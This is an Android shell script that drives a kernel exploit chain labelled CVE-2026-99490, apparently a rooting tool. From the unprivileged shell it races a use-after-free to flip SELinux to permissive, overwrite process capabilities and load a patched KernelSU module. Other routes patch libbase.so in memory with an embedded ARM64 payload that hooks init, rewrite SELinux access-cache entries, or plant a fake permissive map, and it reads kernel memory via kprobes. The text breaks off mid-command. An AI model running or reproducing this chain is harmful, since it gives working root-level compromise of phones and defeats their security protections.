#!/system/bin/sh
# cve99490-run.sh — CVE-2026-99490 P3 chain wrapper (shell side, uid 2000).
#
# Two single-shot P3 phases (the verified runbook order): E writes
# selinux_state, then C writes the private cred's capabilities and loads the
# manager LKO with finit_module(allow_shell=1).  Each phase is one race and
# is never retried; a lost race can panic, so the App re-runs only after the
# user explicitly asks and the device is rebooted.
#
# App-side choices:
#   - slide comes from 99490's own tracefs call-site (wprobe), exported as
#     CVE99490_SLIDE;
#   - the manager LKO is carved from the selected manager APK and patched for
#     this boot by ko_patch, at the path the engine opens (P3_LOAD);
#   - after the module is live, cve99490-post.sh runs as a KSU-domain root
#     child through the su that allow_shell=1 provides.
#
# env from the App:
#   CVE99490_ENGINE CVE99490_MANAGER_KO CVE99490_SYMS CVE99490_KO_PATCH
#   CVE99490_POST CVE99490_KSUD CVE99490_KSU_LIB_DIR CVE99490_SELINUX_HIDE
#   CVE99490_SU_COMPAT CVE99490_KERNEL_UMOUNT CVE99490_ADB_ROOT
#   CVE99490_MANAGER_PKG CVE99490_SLIDE
#   CVE99490_INITLOAD=1 CVE99490_TRIGGER_PKG  (route 3: enforce-only
#     page-cache init-domain load; selinux_state is never written)
D=/data/local/tmp
BIN=${CVE99490_ENGINE:-$D/cve99490}
KO_SRC=${CVE99490_MANAGER_KO:-$D/cve99490-manager.ko}
KO_OUT=$D/cve99490-manager-patched.ko
KOPATCH=${CVE99490_KO_PATCH:-$D/cve99490-ko_patch}
SYMS=${CVE99490_SYMS:-$D/cve99490-syms.txt}
PROFILE=${CVE99490_PROFILE:-$D/cve99490.profile}
export CVE99490_PROFILE="$PROFILE"
PROFILE_RELEASE=$(sed -n 's/^release=//p' "$PROFILE" 2>/dev/null)
SELINUX_STATE_LINK=$(sed -n 's/^selinux_state=//p' "$PROFILE" 2>/dev/null)
POST=${CVE99490_POST:-$D/cve99490-post.sh}
KSUD=${CVE99490_KSUD:-$D/cve99490-ksud}
KSU_LIB_DIR=${CVE99490_KSU_LIB_DIR:-$D/HyperBreak/ksu}
OPTS=$D/cve99490_options
DONE=$D/cve99490.done
POSTLOG=$D/cve99490-post.log
SELINUX_HIDE=${CVE99490_SELINUX_HIDE:-0}
SU_COMPAT=${CVE99490_SU_COMPAT:-1}
KERNEL_UMOUNT=${CVE99490_KERNEL_UMOUNT:-1}
ADB_ROOT=${CVE99490_ADB_ROOT:-0}
MANAGER_PKG=${CVE99490_MANAGER_PKG:-}
# permissive_map（P3_EBITMAP）方式：只在无 KSU 的干净 boot 上用（策略
# permissive_map 必须为空），由 ebitmap 模式装一条假 ebitmap 链、触发 init
# 域加载后经同一 16 字节字段恢复原值。
EBITMAP=${CVE99490_EBITMAP:-0}

# A killed run can leave kmem tracing enabled; disable it on exit.  The
# engine's own cleanup handles the normal path.
cleanup_trace() {
  echo 0 > /sys/kernel/tracing/events/kmem/enable 2>/dev/null
  echo 0 > /sys/kernel/tracing/events/kmem/rss_stat/enable 2>/dev/null
}
cleanup_all() { rm -rf "$D/cve99490.lock"; cleanup_trace; type il_cleanup_events >/dev/null 2>&1 && il_cleanup_events; type il_restore >/dev/null 2>&1 && il_restore; }
trap cleanup_all EXIT HUP INT TERM

if [ ! -s "$PROFILE" ]; then
  echo "HB99490_PROFILE=missing"
  exit 2
fi
if [ -z "$PROFILE_RELEASE" ] || [ "$PROFILE_RELEASE" != "$(uname -r)" ]; then
  echo "HB99490_PROFILE=release_mismatch"
  exit 2
fi
if ! printf '%s\n' "$SELINUX_STATE_LINK" | grep -Eq '^0x[0-9a-f]{16}$'; then
  echo "HB99490_PROFILE=bad_selinux_state"
  exit 2
fi
echo "HB99490_PROFILE=ok"

# Single-run lock: two P3 races at once can panic.  A stale lock from a
# crashed run is cleared only when the recorded PID is gone.
LOCK=$D/cve99490.lock
if ! mkdir "$LOCK" 2>/dev/null; then
  OLD=$(cat "$LOCK/pid" 2>/dev/null)
  if [ -n "$OLD" ] && kill -0 "$OLD" 2>/dev/null; then
    echo "HB99490_LOCKED=1"
    echo "HB99490_DONE=0 rc=already_running enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    exit 1
  fi
  rm -rf "$LOCK"
  mkdir "$LOCK" 2>/dev/null || exit 1
fi
echo $$ > "$LOCK/pid"
# Never inherit the panic-amplifying CPU1 hog from a caller's environment.
unset P3_CPU1_HOG

rm -f "$DONE" "$POSTLOG" "$KO_OUT" "$KO_OUT.tmp" \
      "$D/cve99490-ko.log" "$D/cve99490-engine-e.log" "$D/cve99490-engine-c.log" "$D/cve99490-run.log"
echo "HB99490_ENFORCE_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
T0=$(date +%s)
phase() { echo "HB99490_T_$1=$(( $(date +%s) - T0 ))"; }

# Device state: KSU already live is a normal warm case (the other routes
# handle it too).  The cold-boot work (slide/KO/E/C) is unnecessary, and
# only the no-KSU cold boot is validated for the P3 race; skip the race and
# complete the userspace stage instead.
KSU_LIVE=$(grep -Ec '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null)
WARM=0
if [ "$KSU_LIVE" != "0" ]; then
  # ebitmap 路线要求 permissive_map 为空；KSU 已 live 的 boot 上它非空，
  # 装假链会覆盖真实链表。这里直接拒绝，绝不退回 warm 路径假装成功。
  if [ "$EBITMAP" = "1" ]; then
    echo "HB99490_EBITMAP=fail(warm)"
    echo "HB99490_DONE=0 rc=ebitmap_needs_clean_boot enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    exit 1
  fi
  WARM=1
  echo "HB99490_WARM=1"
  echo "HB99490_SLIDE=warm"
  echo "HB99490_KO_PATCH_RC=skip"
  echo "HB99490_P3SEL=ok(warm)"
  echo "HB99490_CRED=ok(warm)"
  echo "HB99490_ENGINE_RC=skip"
  echo "HB99490_MODULE=eexist"
  phase warm
else
  # Cold boot: safe preflight first.  stage2safe proves free/reclaim/target
  # layout and the canary without sending any report or touching the
  # dangling pointer.  Only a clean preflight may proceed to the P3 race.
  # It is safe to retry: the 8k reclaim check can miss once under load
  # (2026-11-28 14:34 first attempt failed, immediate retry passed).
  SAFE_OK=0
  SAFE_TRY=0
  while [ "$SAFE_TRY" -lt 3 ]; do
    SAFE_TRY=$((SAFE_TRY+1))
    "$BIN" stage2safe > "$D/cve99490-safe.log" 2>&1
    if grep -q 'SAFE_RECLAIM_OK' "$D/cve99490-safe.log" 2>/dev/null; then
      SAFE_OK=1
      break
    fi
    sleep 0.1
  done
  echo "HB99490_PREFLIGHT_TRIES=$SAFE_TRY"
  if [ "$SAFE_OK" -eq 1 ]; then
    echo "HB99490_PREFLIGHT=ok"
  else
    echo "HB99490_PREFLIGHT=fail"
    echo "HB99490_DONE=0 rc=preflight_failed enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    exit 1
  fi
  phase safe

# 1) Slide from 99490's own tracefs call-site (wprobe).  The App fail-closed
#    before starting if it could not get a 2 MiB aligned value.
if [ -n "${CVE99490_SLIDE:-}" ]; then
  SLIDE=${CVE99490_SLIDE#0x}
else
  SLIDE=""
fi
if [ -z "$SLIDE" ]; then
  echo "HB99490_SLIDE=fail"
  echo "HB99490_DONE=0 rc=slide_missing enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
  exit 1
fi
echo "HB99490_SLIDE=0x$SLIDE"
phase slide

# 2) Patch the carved manager LKO for this boot's slide.  Atomic rename: the
#    engine either sees no file (it refuses) or the complete image.
# track_throne 条件 cred：ksu_cred 已初始化时用它（ksu 域可读
# packages.list，管理器 App 才能完成签名识别），为空时退回 init_cred。
TRACK_COND=1
if [ "$MANAGER_PKG" = "dev.maplesu.manager" ] || [ "${CVE99491_FLAVOR:-}" = "maplesu" ]; then TRACK_COND=0; fi
TRACK_THRONE_COND="$TRACK_COND" "$KOPATCH" "$KO_SRC" "$KO_OUT.tmp" "$SYMS" "0x$SLIDE" "$(uname -r)" > "$D/cve99490-ko.log" 2>&1
KRC=$?
# Require the patcher's explicit MISSING=0 before any race; a KO with
# unresolved symbols must never reach finit_module.
if [ "$KRC" -eq 0 ] && ! grep -Eq '^PATCHED=[0-9]+ MISSING=0 ' "$D/cve99490-ko.log" 2>/dev/null; then
  KRC=1
fi
if [ "$KRC" -eq 0 ] && [ -s "$KO_OUT.tmp" ]; then
  mv -f "$KO_OUT.tmp" "$KO_OUT"
else
  rm -f "$KO_OUT.tmp"
  KRC=1
fi
tail -3 "$D/cve99490-ko.log"
echo "HB99490_KO_PATCH_RC=$KRC"
phase ko
if [ "$KRC" -ne 0 ]; then
  echo "HB99490_DONE=0 rc=ko_patch_failed enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
  exit 1
fi


# 3a-pre) Optional init-domain page-cache strategy: validate the whole
#         recipe before any kernel write, so a bad run never opens the
#         permissive window.  A KSU su, if already present, also clears a
#         previous run's root-owned residue (shell cannot unlink it).
INITLOAD=${CVE99490_INITLOAD:-0}
CRED_SKIP=0
IL_PRE_OK=0
# 两条路线共用同一套 libbase 页写载荷/读服务/自清理：路线3（AVC）
# 与 permissive_map（ebitmap）。预检相同：hook/cave 原始字节、无残留标记、
# 打过补丁的 KO 就位。
if [ "$INITLOAD" = "1" ] || [ "$EBITMAP" = "1" ]; then
  # libbase GetProperty init hook (fork child -> KernelSU late-load).
  # The payload runs in init (pid 1), optionally serves hb.cmd to tracefs,
  # then forks; the child (pid != 1) performs init_module so KSU takes
  # ksu_late_loaded=true and applies the ksu domain/rules itself.
  IL_LIB=/system/lib64/libbase.so
  IL_HOOK_OFF=0x1790c
  IL_HOOK_ORIG=ff4301d1
  IL_HOOK_BRANCH=e95b0014
  IL_CAVE_OFF=0x2e8b0
  IL_CAVE_LEN=1276
  IL_PAYLOAD='ff030cd1e00700a9e20f01a9e41702a9e61f03a9e82704a9ea2f05a9ec3706a9ee3f07a9f04708a9f24b00f9fe4f00f9ff5300f9ff5700f9ff5b00f9ff5f00f9090040390a0840f93f0100724a15809a4b0140f98cac8cd24cacaef2ecccc5f20caeecf27f010ceb011b0054881580d2010000d41f0400f1811a0054600c8092011c0010020080d2030080d2080780d2010000d41f0000f16b0a0054e90300aae00309aae1030491024080d2e80780d2010000d4ea0300aae00309aa280780d2010000d45f0500f1eb080054600c8092611c0070220080d2030080d2080780d2010000d41f0000f14b010054e90300aae00309aaa11f0070220080d2080880d2010000d4e00309aa280780d2010000d4600c809241190030220080d2030080d2080780d2010000d41f0000f1cb050054e90300aae00309aa811a0030220080d2080880d2010000d4e00309aa280780d2010000d4600c809221170030220080d2030080d2080780d2010000d41f0000f1ab030054e90300aae00309aae1030491e2030aaa080880d2010000d4e00309aa280780d2010000d4600c809201160070220080d2030080d2080780d2010000d41f0000f14b010054e90300aae00309aa41190030220080d2080880d2010000d4e00309aa280780d2010000d4881580d2010000d4600c8092a1110070020080d2030080d2080780d2010000d41f0000f14b0e0054280780d2010000d4200280d2010080d2020080d2030080d2040080d2881b80d2010000d4000d00b5600c8092c1130030020080d2030080d2080780d2010000d41f0000f18b000054280780d2010000d45a000014600c809261110070020080d2030080d2080780d2010000d41f0000f14b0a0054e05300f9000080d20102a0d2620080d2430480d204008092050080d2c81b80d2010000d41f0000f1cb070054e05700f9e95b40f90a02a0d23f010aeba2010054e05340f9e15740f92100098b420109cbe80780d2010000d41f0000f1ad000054e95b40f92901008be95b00f9f1ffff17e15b40f93f0001f143050054e05740f9a20f0030280d80d2010000d4e06300f9600c8092e10d0070224880d2833480d2080780d2010000d41f0000f14b010054e05f00f9e05f40f9e1030391820080d2080880d2010000d4e05f40f9280780d2010000d4e06340f9400200b5600c8092810a0030224880d2833480d2080780d2010000d41f0000f14b010054e05f00f9e05f40f9610b0030220080d2080880d2010000d4e05f40f9280780d2010000d4e05740f9800000b40102a0d2e81a80d2010000d4e05340f9600000b4280780d2010000d4000080d2c80b80d2010000d4fe4f40f9e00740a9e20f41a9e41742a9e61f43a9e82744a9ea2f45a9ec3746a9ee3f47a9f04748a9f24b40f9ff030c91ff4301d119a3ff172f646174612f6d656469612f302f6363636f64726f69642f68622e636d64002f646174612f6d656469612f302f6363636f64726f69642f68622e676f002f7379732f6b65726e656c2f74726163696e672f6b70726f62655f6576656e7473002f7379732f6b65726e656c2f74726163696e672f6576656e74732f6b70726f6265732f656e61626c65000a002f646174612f6d656469612f302f6363636f64726f69642f68622e6b6f002f646174612f6d656469612f302f6363636f64726f69642f68622e6c6f61646564002f646174612f6d656469612f302f6363636f64726f69642f68622e72630031003000616c6c6f775f7368656c6c3d310000'
  IL_HOOK=0; IL_CAVE=0
  il_pipe() {
    unset P3_CREDLEAK P3_LOAD P3_SELINUX P3_WDATA P3_WOFF P3_WCOUNT P3_WSIZE P3_WRSIZE P3_TMAX_VICTIM
    export WACOM_99490_RACE=1 WORKTOUCH_RACE=1
    export P3_TMAX=1 P3_TMAX_PIPE=1
    export P3_TMAX_PIPE_FILE=$IL_LIB
    export P3_TMAX_PIPE_OFF=$1
    export P3_TMAX_PIPE_DATA=$2
    "$BIN" worktouch_race 1024 > "$D/cve99490-engine-il-$3.log" 2>&1
    grep -q 'WORKTOUCH_TMAX_PIPE=ok' "$D/cve99490-engine-il-$3.log" 2>/dev/null
  }
  il_zeros() { for i in $(seq 1 "$1"); do printf 00; done; }
  IL_RESTORED=0
  il_restore() {
    [ "$IL_RESTORED" = "1" ] && return 0
    IL_RESTORED=1
    [ "${IL_HOOK:-0}" = "1" ] && { il_pipe $IL_HOOK_OFF $IL_HOOK_ORIG rhook || true; IL_HOOK=0; }
    [ "${IL_CAVE:-0}" = "1" ] && { il_pipe $IL_CAVE_OFF "$(il_zeros $IL_CAVE_LEN)" rcave || true; IL_CAVE=0; }
    # 回读页缓存确认恢复（hook 未回而 cave 已归零会让 init 崩溃）。
    IL_HR=$(dd if=$IL_LIB bs=1 skip=$((IL_HOOK_OFF)) count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
    IL_CZ=$(dd if=$IL_LIB bs=1 skip=$((IL_CAVE_OFF)) count=16 2>/dev/null | od -An -tx1 | tr -d ' \n')
    if [ "$IL_HR" != "$IL_HOOK_ORIG" ] || [ "$IL_CZ" != "00000000000000000000000000000000" ]; then
      echo "HB99490_RESTORE_RETRY=1 hook=$IL_HR cave=$IL_CZ"
      if [ "$IL_HR" != "$IL_HOOK_ORIG" ]; then
        il_pipe $IL_HOOK_OFF $IL_HOOK_ORIG rhook2 || true
      fi
      if [ "$IL_CZ" != "00000000000000000000000000000000" ]; then
        il_pipe $IL_CAVE_OFF "$(il_zeros $IL_CAVE_LEN)" rcave2 || true
      fi
      IL_HR=$(dd if=$IL_LIB bs=1 skip=$((IL_HOOK_OFF)) count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
      IL_CZ=$(dd if=$IL_LIB bs=1 skip=$((IL_CAVE_OFF)) count=16 2>/dev/null | od -An -tx1 | tr -d ' \n')
    fi
    echo "HB99490_RESTORE_HOOK=$IL_HR"
    [ "$IL_HR" = "$IL_HOOK_ORIG" ] || echo "HB99490_REBOOT_REQUIRED=1"
  }
  # Delete the kprobe dyn-events the AVC read service created.  Direct write
  # via KSU root when the load worked (bounded sweep); the engine already
  # deletes its own per-run events through the hook, so this only clears
  # residue from previous runs.  tracing_on is always reset.
  il_cleanup_events() {
    echo 0 > /sys/kernel/tracing/tracing_on 2>/dev/null
    if su -c true >/dev/null 2>&1; then
      su -c 'echo 0 > /sys/kernel/tracing/events/kprobes/enable 2>/dev/null; i=0; while [ $i -lt 40 ]; do n=$(sed -n "s#^[pr]:kprobes/\([^ ]*\).*#\1#p" /sys/kernel/tracing/kprobe_events 2>/dev/null | head -1); [ -z "$n" ] && break; echo "-:kprobes/$n" >> /sys/kernel/tracing/kprobe_events 2>/dev/null; i=$((i+1)); done' >/dev/null 2>&1
    fi
  }
  # Preflight: exact target bytes, no stale markers, and the patched KO.
  IL_HOOK_NOW=$(dd if=$IL_LIB bs=1 skip=$((IL_HOOK_OFF)) count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
  IL_CAVE_NOW=$(dd if=$IL_LIB bs=1 skip=$((IL_CAVE_OFF)) count=8 2>/dev/null | od -An -tx1 | tr -d ' \n')
  IL_STALE=0
  for M in /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.ko; do
    [ -e "$M" ] && IL_STALE=1
  done
  [ -s "$KO_OUT" ] || IL_STALE=2
  # An interrupted run (panic before il_restore) leaves hb.* markers on
  # /sdcard; after a reboot the page cache is clean again, so the markers
  # alone are harmless residue.  Remove them instead of blocking every retry.
  if [ "$IL_STALE" = "1" ] && [ "$IL_HOOK_NOW" = "$IL_HOOK_ORIG" ] && [ "$IL_CAVE_NOW" = "0000000000000000" ]; then
    rm -f /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.ko
    echo "HB99490_INITLOAD_PREFLIGHT=clean(stale-markers-removed)"
    IL_STALE=0
    for M in /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.ko; do
      [ -e "$M" ] && IL_STALE=1
    done
  fi
  if [ "$IL_HOOK_NOW" != "$IL_HOOK_ORIG" ] || [ "$IL_CAVE_NOW" != "0000000000000000" ] || [ "$IL_STALE" != "0" ]; then
    echo "HB99490_INITLOAD_PREFLIGHT=fail hook=$IL_HOOK_NOW cave=$IL_CAVE_NOW stale=$IL_STALE ko=$( [ -s "$KO_OUT" ] && echo ok || echo missing )"
    echo "HB99490_DONE=0 rc=initload_preflight enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    exit 1
  fi
  IL_PRE_OK=1
  echo "HB99490_INITLOAD_PREFLIGHT=ok"
fi
# 3a) E shot: one P3 race writes selinux_state -> permissive.  P3_CPU1_HOG
#     is deliberately unset: it amplifies the lost-race panic
#     (WRITE-RESEARCH §13.10/§13.14).  P3_SAME_CPU keeps the work, the
#     destroy and the reclaim burst on one CPU: the UHID_STOP wakeup
#     preempts the kworker, so the parse cannot run concurrently with the
#     destroy (the +0x2d4 drvdata-NULL panic).  P3_DESTROY_MAX_US=3000
#     skips phase 4 when destroy is too slow (safe loss).  If the device is
#     already permissive, skip this race entirely (one less panic chance).
export WACOM_99490_RACE=1
export P3_SAME_CPU=1
export P3_FORCE_PHASE4=1
export P3_PAD_BOTH=1
export P3_DESTROY_MAX_US=3000
export P3_MAIN_SPRAY=64
SEL_OK=0
# One race per boot: a lost p3 race can leave the kernel parsing a stale
# object and panic on a later run, so the default is a single attempt.
# CVE99490_RACE_ATTEMPTS>1 is an explicit operator override.
ATTEMPTS=${CVE99490_RACE_ATTEMPTS:-1}
ENF0=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$EBITMAP" = "1" ]; then
  # permissive_map 路线同样不写 selinux_state：假 ebitmap 链只放宽
  # allow_shell 相关检查，enforcing 保持 1。
  echo "HB99490_P3SEL=skip(ebitmap)"
elif [ "$INITLOAD" = "1" ]; then
  # Route 3 (AVC) replaces the permissive window entirely: the init-domain
  # load is allowed by an in-place AVC node update, so selinux_state is
  # never written and enforcing stays 1 for the whole chain.
  echo "HB99490_P3SEL=skip(avc)"
elif [ "$ENF0" = "0" ]; then
  echo "HB99490_P3SEL=ok(existing)"
  SEL_OK=1
else
  unset P3_CREDLEAK P3_LOAD P3_WDATA P3_SELINUX
  export P3_SELINUX=1
  E_TRY=0
  while [ "$E_TRY" -lt "$ATTEMPTS" ]; do
    E_TRY=$((E_TRY+1))
    "$BIN" p3 24 > "$D/cve99490-engine-e.log" 2>&1
    ERC_E=$?
    tail -12 "$D/cve99490-engine-e.log"
    if grep -q 'P3SEL done .*enforce="0"' "$D/cve99490-engine-e.log" 2>/dev/null; then
      SEL_OK=1
      break
    fi
    echo "HB99490_E_ATTEMPT=$E_TRY fail"
    sleep 0.05
  done
  echo "HB99490_E_TRIES=$E_TRY"
  if [ "$SEL_OK" -eq 1 ]; then
    echo "HB99490_P3SEL=ok"
  else
    echo "HB99490_P3SEL=fail"
  fi
fi
phase engine_e

# 3c) Route 3: enforce-only init-domain load (CVE99490_INITLOAD=1).
#     The libbase GetProperty hook lets init serve the AVC slot read, and a
#     forked child (pid != 1) performs init_module; the (init, system,
#     module_load) deny node is rewritten in place (allowed/auditdeny=~0)
#     by one worktouch report write, then KSU's late-load applies the ksu
#     domain and avc_ss_reset() flushes the patched node.  selinux_state is
#     never touched: enforcing stays 1.  Each page write/restore is one
#     single-shot worktouch UAF and is never retried.
if [ "$INITLOAD" = "1" ] && [ "$IL_PRE_OK" = "1" ]; then
  CRED_SKIP=1
  echo "HB99490_INITLOAD=avc"
  MODULE=fail
  IL_RC="none"
  # The hook (init, root) reads the raw /data/media paths; the shell stages
  # through the FUSE view (/sdcard/cccodroid) and reads the markers back.
  rm -f /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd /sdcard/cccodroid/hb.go
  if cp "$KO_OUT" /sdcard/cccodroid/hb.ko 2>/dev/null; then
    if il_pipe $IL_CAVE_OFF "$IL_PAYLOAD" cave; then
      IL_CAVE=1
      if il_pipe $IL_HOOK_OFF $IL_HOOK_BRANCH hook; then
        IL_HOOK=1
        echo "HB99490_INITLOAD=paged"
        # The engine prepares the deny node with a denied init_module
        # attempt, patches it inside the same worktouch run, then triggers
        # the fork child to load.  No E write, no cred stage.
        unset P3_SELINUX P3_CREDLEAK P3_LOAD P3_WDATA P3_WOFF P3_WCOUNT P3_WSIZE P3_WRSIZE P3_TMAX P3_TMAX_PIPE P3_TMAX_VICTIM
        export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 P3_AVC=1
        "$BIN" worktouch_race 1024 > "$D/cve99490-engine-avc.log" 2>&1
        ERC_AVC=$?
        tail -10 "$D/cve99490-engine-avc.log"
        IL_RC=$(sed -n 's/.*AVC_LOAD loaded=[a-z]* rc=\([0-9a-f]*\).*/\1/p' "$D/cve99490-engine-avc.log" 2>/dev/null | tail -1)
        unset P3_AVC
        if grep -q 'AVC_LOAD loaded=true' "$D/cve99490-engine-avc.log" 2>/dev/null || grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
          MODULE=loaded
        elif [ "$IL_RC" = "efffffff" ]; then
          MODULE=eexist; WARM=1
        elif [ "$IL_RC" = "f3ffffff" ]; then
          MODULE=denied
        fi
        echo "HB99490_INITLOAD_ENGINE_RC=$ERC_AVC"
        echo "HB99490_INITLOAD_RC=${IL_RC:-none}"
        echo "HB99490_INITLOAD_RESULT=$MODULE enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
      else
        echo "HB99490_INITLOAD=hook_write_fail"
      fi
    else
      echo "HB99490_INITLOAD=cave_write_fail"
    fi
  else
    echo "HB99490_INITLOAD=ko_stage_fail"
  fi
  # Self-cleanup on both paths: kprobe events, both page-cache patches,
  # markers and the staged KO.  The EXIT trap repeats il_restore if a
  # signal lands mid-way.
  il_cleanup_events
  il_restore
  rm -f /sdcard/cccodroid/hb.ko /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd
  echo "HB99490_ENGINE_RC=skip(initload)"
  echo "HB99490_MODULE=$MODULE"
  echo "HB99490_CRED=skip(initload)"
  phase engine_il
fi

# 3d) Route 2 (permissive_map / P3_EBITMAP): clean boot only.
#     One 16-byte worktouch report write installs a fake ebitmap chain as
#     policydb.permissive_map (ebitmap {node, highbit} at policy+0x238), the
#     engine fires init's GetProperty hook itself (hb.go is pre-staged so the
#     forked child runs init_module on the patched KO), then restores the
#     saved head/highbit through the same field and holds the sockets until
#     the shell confirms the map is back (hb.mapok) or asks for a retry.
#     selinux_state is never written: enforcing stays 1 throughout.
if [ "$EBITMAP" = "1" ]; then
  CRED_SKIP=1
  MODULE=fail
  EBM_OK=0
  EBM_INS=0
  EBM_RS=0
  EBM_VERIFIED=0
  EBM_RETRY=0
  EBITMAP_LOAD_RC=none
  echo "HB99490_EBITMAP=start"
  if [ "$ENF0" != "1" ]; then
    echo "HB99490_EBITMAP=fail(not_enforcing:$ENF0)"
    echo "HB99490_DONE=0 rc=ebitmap_not_enforcing enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    il_restore
    exit 1
  fi
  # shell 读不到该 sysctl 是常态（SELinux），引擎在同样情况下按“记录的 0”
  # 继续；这里保持一致，只有读到确定的非 0 值才 fail-closed。
  POW=$(cat /proc/sys/kernel/panic_on_warn 2>/dev/null)
  if [ -n "$POW" ] && [ "$POW" != "0" ]; then
    echo "HB99490_EBITMAP=fail(panic_on_warn=$POW)"
    echo "HB99490_DONE=0 rc=ebitmap_panic_on_warn enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    il_restore
    exit 1
  fi
  [ -z "$POW" ] && echo "HB99490_EBITMAP=note(panic_on_warn_unreadable;recorded=0)"
  # 64-bit hex add / little-endian byte order without shell arithmetic
  # (mksh integers are 32-bit; the slide exceeds that).
  eb_add() {
    printf '%s %s\n' "$1" "$2" | awk '
      function hv(c){ return index("0123456789abcdef", tolower(c)) - 1 }
      function hc(v){ return substr("0123456789abcdef", v + 1, 1) }
      { a = tolower($1); b = tolower($2);
        sub(/^0x/, "", a); sub(/^0x/, "", b);
        while (length(a) < 16) a = "0" a;
        while (length(b) < 16) b = "0" b;
        c = 0; r = "";
        for (i = 15; i >= 0; i--) {
          s = hv(substr(a, i + 1, 1)) + hv(substr(b, i + 1, 1)) + c;
          c = int(s / 16); r = hc(s % 16) r;
        }
        print "0x" r }'
  }
  eb_bytes() {
    printf '%s' "$1" | awk '{ s = tolower($0); sub(/^0x/, "", s);
      while (length(s) < 16) s = "0" s; r = "";
      for (i = 14; i >= 0; i -= 2) r = r substr(s, i + 1, 2);
      print r }'
  }
  # 读服务按 kprobe 定宽打印（带前导零），比较前必须归一化。
  eb_norm() {
    v=${1#0x}
    v=$(printf '%s' "$v" | sed 's/^0*//')
    [ -z "$v" ] && v=0
    printf '%s' "$v"
  }
  # 200 ms-window read service through the init payload (the engine's own
  # readu32 window is too short after tracedown).  The 99490 payload never
  # deletes its probes and dyn-event names may repeat, so a fixed name would
  # make every stale probe fire on getpid and tail -1 could return another
  # read's value.  eb_rd64 runs inside $(...) so counters set there are lost
  # in the parent; the event name is derived from the address instead, and
  # the cleanup list goes to a file (which crosses the subshell boundary).
  EB_DEL=$D/cve99490-ebm-del
  rm -f "$EB_DEL"
  eb_rd64() {
    N="hbe$(printf '%s' "${1#0x}" | tr -d '\n')"
    i=0
    while [ $i -lt 5 ]; do
      i=$((i+1))
      printf -- '-:kprobes/%s\n' "$N" >> "$EB_DEL" 2>/dev/null
      printf 'p:%s __arm64_sys_getpid v=@%s:x64\n' "$N" "$1" > /sdcard/cccodroid/hb.cmd
      : > /sys/kernel/tracing/trace 2>/dev/null
      echo 1 > /sys/kernel/tracing/tracing_on 2>/dev/null
      setprop security.perf_harden 1
      sleep 0.008
      setprop security.perf_harden 0
      sleep 0.200
      echo 0 > /sys/kernel/tracing/tracing_on 2>/dev/null
      rm -f /sdcard/cccodroid/hb.cmd
      V=$(grep "$N:" /sys/kernel/tracing/trace 2>/dev/null | tail -1 | sed -n 's/.* v=\(0x[0-9a-f]*\).*/\1/p')
      [ -n "$V" ] && { printf '%s' "$V"; return 0; }
      sleep 0.1
    done
    return 1
  }

  echo 0 > /sys/kernel/tracing/events/kmem/enable 2>/dev/null
  echo 0 > /sys/kernel/tracing/events/kmem/rss_stat/enable 2>/dev/null
  rm -f /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.cmd /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.loaded
  rm -f /data/local/tmp/hb.mapok /data/local/tmp/hb.mapretry
  ERC_EBM=skip
  if cp "$KO_OUT" /sdcard/cccodroid/hb.ko 2>/dev/null; then
    if il_pipe $IL_CAVE_OFF "$IL_PAYLOAD" ecave; then
      IL_CAVE=1
      if il_pipe $IL_HOOK_OFF $IL_HOOK_BRANCH ehook; then
        IL_HOOK=1
        echo "HB99490_EBITMAP=paged"
        STATE=$(eb_add "$SELINUX_STATE_LINK" "0x$SLIDE")
        # policy 在 selinux_state.policy（+0x48），+0 是 0x01 模式字段；
        # 读错偏移会得到 0x0100... 的“假 policy”。
        POLICY=$(eb_rd64 "$(eb_add "$STATE" 0x48)") || POLICY=""
        case "$POLICY" in 0x*) ;; *) POLICY="";; esac
        if [ -z "$POLICY" ]; then
          echo "HB99490_EBITMAP=fail(read_policy)"
        else
          TGT=$(eb_add "$POLICY" 0x238)
          HEAD0=$(eb_rd64 "$TGT") || HEAD0=""
          HIGH0=$(eb_rd64 "$(eb_add "$TGT" 0x8)") || HIGH0=""
          # 读失败不能归一化成 0 被当成“空 map”；标成非 0x 值让下面的
          # 干净检查 fail-closed。
          case "$HEAD0" in 0x*) ;; *) HEAD0="read-fail" ;; esac
          case "$HIGH0" in 0x*) ;; *) HIGH0="read-fail" ;; esac
          echo "HB99490_EBITMAP=target policy=$POLICY tgt=$TGT head=$HEAD0 high=$HIGH0"
          if [ "$(eb_norm "$HEAD0")" = "0" ] && [ "$(eb_norm "$HIGH0")" = "0" ]; then
            RESTORE=$(eb_bytes "$HEAD0")$(eb_bytes "$HIGH0")
            : > /sdcard/cccodroid/hb.go
            unset P3_SELINUX P3_CREDLEAK P3_LOAD P3_WDATA P3_WOFF P3_WCOUNT \
                  P3_WSIZE P3_WRSIZE P3_TMAX P3_TMAX_VICTIM P3_AVC \
